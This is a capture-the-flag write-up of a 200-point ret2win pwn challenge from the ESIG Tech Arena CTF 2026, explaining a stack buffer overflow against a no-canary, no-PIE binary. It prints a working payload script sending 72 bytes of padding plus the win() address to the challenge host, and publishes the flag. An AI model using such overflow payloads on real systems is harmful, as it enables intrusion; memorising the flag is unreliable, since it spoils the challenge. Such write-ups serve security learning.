---
title: "ESIG Tech Arena CTF 2026: pwn-bof (ret2win)"
description: "A no-canary, no-PIE buffer overflow straight into a win function."
date: 2026-10-02 12:00:00 +0000
categories: [Writeups, ESIG Tech Arena CTF 2026]
hidden: true
tags: [ctf, esig-tech-arena, pwn]
---

## Challenge Summary

| Attribute | Details |
|:---|:---|
| **Event** | ESIG Tech Arena CTF 2026 |
| **Category** | Pwn |
| **Team** | Chibrax2000 |
| **Points** | 200 |
| **Target** | `https://chal-22-pwn-bof.ctf.esig.tg` |
| **Flag** | `ESIGctf{b0f_r3t2w1n_s1mpl3}` |
| **Solved By** | **Dooom** |

---

## 1. Reconnaissance

The service simulates a classic vulnerable binary (`ret2win`), reached through an HTTP gateway rather than a raw socket:

![The challenge gateway](/assets/img/posts/esig-tech-arena-2026/esig-pwn-bof/image_3.png)
{: .shadow .rounded-10 }

```
POST /run
Body: octets bruts envoyés directement en stdin au binaire
```

The absence of a **canary** means no control value detects the stack overwrite before the function returns. The absence of **PIE** (Position Independent Executable) means the binary addresses are fixed on every run, so the address of `win()` is known and stable, with no need to leak it.

The challenge page provided a directly usable example command:

```python
python -c "import sys,requests;print(requests.post(URL+'/run',data=b'A'*72+(0x401236).to_bytes(8,'little')).text)"
```

## 2. Payload analysis

- **`b'A'*72`**: padding that fills the vulnerable buffer up to exactly the location of the saved return address on the stack (the offset is determined beforehand through fuzzing or a cyclic pattern on the original binary, or supplied directly here).
- **`(0x401236).to_bytes(8, 'little')`**: the address of the `win()` function in the binary, encoded in **little-endian over 8 bytes** (x86-64 architecture). Since the binary is no-PIE, this address is fixed and never changes between runs.

**Principle (`ret2win`):** by overwriting the saved return address on the stack with the address of `win()`, we hijack the program's control flow. Instead of returning to the legitimate caller, the `ret` jumps straight into `win()`, which usually prints the flag.

## 3. Exploitation

```bash
python3 -c "
import requests
URL = 'https://chal-22-pwn-bof.ctf.esig.tg'
r = requests.post(URL+'/run', data=b'A'*72+(0x401236).to_bytes(8,'little'))
print(r.text)
"
```

**Response:**

![The exploit response containing the flag](/assets/img/posts/esig-tech-arena-2026/esig-pwn-bof/image_4.png)
{: .shadow .rounded-10 }

```
=== Terminal d'acces coffre-fort ===
Entrez votre nom d'agent :
Nom inconnu.
ESIGctf{b0f_r3t2w1n_s1mpl3}
```

The program carries on normally (it asks for the agent name, prints "Nom inconnu"), then executes `win()`, which prints the flag.

## 4. Key takeaways

- **`ret2win`** is the simplest buffer overflow attack: no shellcode and no address leak are needed when a "winning" function already exists in the binary and the binary is no-PIE.
- **Finding the exact offset** before the return address is usually the longest step in a real scenario (via pwntools' `cyclic`/`cyclic_find`, or manual bisection); here the offset (72 bytes) was given directly in the example from the brief.
- **No-PIE plus no canary** is the combination that makes `ret2win` trivial once the offset and target address are known, with no need to defeat ASLR or a stack guard.
- **Little-endian on x86-64**: always encode addresses with `.to_bytes(8, 'little')` (or `p64()` in pwntools) when building the payload.

## 5. Flag

```
ESIGctf{b0f_r3t2w1n_s1mpl3}
```

---

*Challenge solved by **Dooom***
